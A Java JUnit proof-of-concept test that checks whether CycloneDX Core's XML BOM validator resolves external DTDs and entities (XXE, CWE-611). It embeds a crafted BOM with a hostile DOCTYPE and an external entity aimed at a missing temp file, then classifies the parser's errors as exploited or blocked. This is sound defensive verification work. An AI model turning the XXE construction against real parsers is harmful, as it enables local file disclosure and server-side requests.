// Tier-2 PoC oracle - CycloneDX Core (Java) CWE-611 (XXE in XML BOM validation path).
// Drop into src/test/java/org/cyclonedx/ and run:  mvn -q test -Dtest=CycloneDx737PoCTest
// Asserts the SECURITY EFFECT (the validator resolves an external DTD / entity for an
// attacker-supplied BOM), NOT the maintainer's exact "accessExternalDTD" message. On the
// vulnerable tree the external DTD is fetched (the parser reaches out and the failure is
// a resolution/IO failure); on the patched tree external DTD access is refused up front.
package org.cyclonedx;

import org.cyclonedx.exception.ParseException;
import org.cyclonedx.parsers.XmlParser;
import org.junit.jupiter.api.Test;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.List;

import static org.junit.jupiter.api.Assertions.fail;

public class CycloneDx737PoCTest {

    @Test
    void validateMustNotResolveExternalEntities() throws Exception {
        // A UNIQUE, NON-EXISTENT external resource. We detect whether the validator tried
        // to REACH it: the vulnerable tree fetches it and fails with an IO/not-found error
        // (proving external resolution happened); the patched tree refuses up front with an
        // access-restriction error, before any fetch. Pointing at a missing file avoids the
        // "entity resolved silently, validation just passes" ambiguity of a real marker.
        String token = "cdx737-xxe-" + System.nanoTime();
        File missing = new File(System.getProperty("java.io.tmpdir"), token + ".dtd");
        if (missing.exists()) {
            missing.delete();
        }
        String missingUri = missing.toURI().toString();

        // A BOM whose DOCTYPE pulls in an external DTD AND an external entity outside the
        // document. Either resolution attempt is an XXE signal.
        String bom =
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n" +
            "<!DOCTYPE bom SYSTEM \"" + missingUri + "\" [<!ENTITY xxe SYSTEM \"" + missingUri + "\">]>\n" +
            "<bom xmlns=\"http://cyclonedx.org/schema/bom/1.5\" " +
            "serialNumber=\"urn:uuid:3e671687-395b-41f5-a30f-a58921a69b79\" version=\"1\">\n" +
            "  <components>\n" +
            "    <component type=\"application\"><name>&xxe;</name><version>1.0</version></component>\n" +
            "  </components>\n" +
            "</bom>\n";

        byte[] bytes = bom.getBytes(StandardCharsets.UTF_8);
        XmlParser parser = new XmlParser();

        List<ParseException> failures;
        try {
            failures = parser.validate(bytes);
        } catch (Exception e) {
            // Any outcome that proves the external resource was reached (e.g. the parser
            // tried to open/resolve it) is an exploit signal; a clean "access not allowed"
            // restriction is the blocked signal and is handled below.
            if (reachedExternalResource(e.toString())) {
                fail("POC_EXPLOIT_SUCCEEDED: validator resolved an external entity -> " + e);
            }
            System.out.println("POC_BLOCKED: external entity access refused -> " + e);
            return;
        }

        for (ParseException f : failures) {
            String msg = String.valueOf(f.getMessage());
            if (reachedExternalResource(msg)) {
                fail("POC_EXPLOIT_SUCCEEDED: validator resolved an external entity -> " + msg);
            }
        }
        System.out.println("POC_BLOCKED: no external entity resolution during validation");
    }

    // Heuristic: the vulnerable path tries to FETCH the external resource and fails with a
    // *resolution/IO* error (DTD fetch, missing file), proving the external resource was
    // reached. The patched path fails earlier with an access-restriction error, before any
    // fetch, so a restriction message is treated as BLOCKED and always takes priority.
    private static boolean reachedExternalResource(String msg) {
        if (msg == null) return false;
        String m = msg.toLowerCase();
        boolean restricted = m.contains("accessexternaldtd") || m.contains("accessexternalschema")
                || m.contains("access is not allowed") || m.contains("restriction set by")
                || m.contains("is not allowed due to restriction");
        if (restricted) {
            return false;
        }
        return m.contains("cdx737-xxe") || m.contains("no such file")
                || m.contains("filenotfound") || m.contains("file not found")
                || m.contains("cannot be found") || m.contains("connection")
                || m.contains("failed to read external dtd");
    }
}
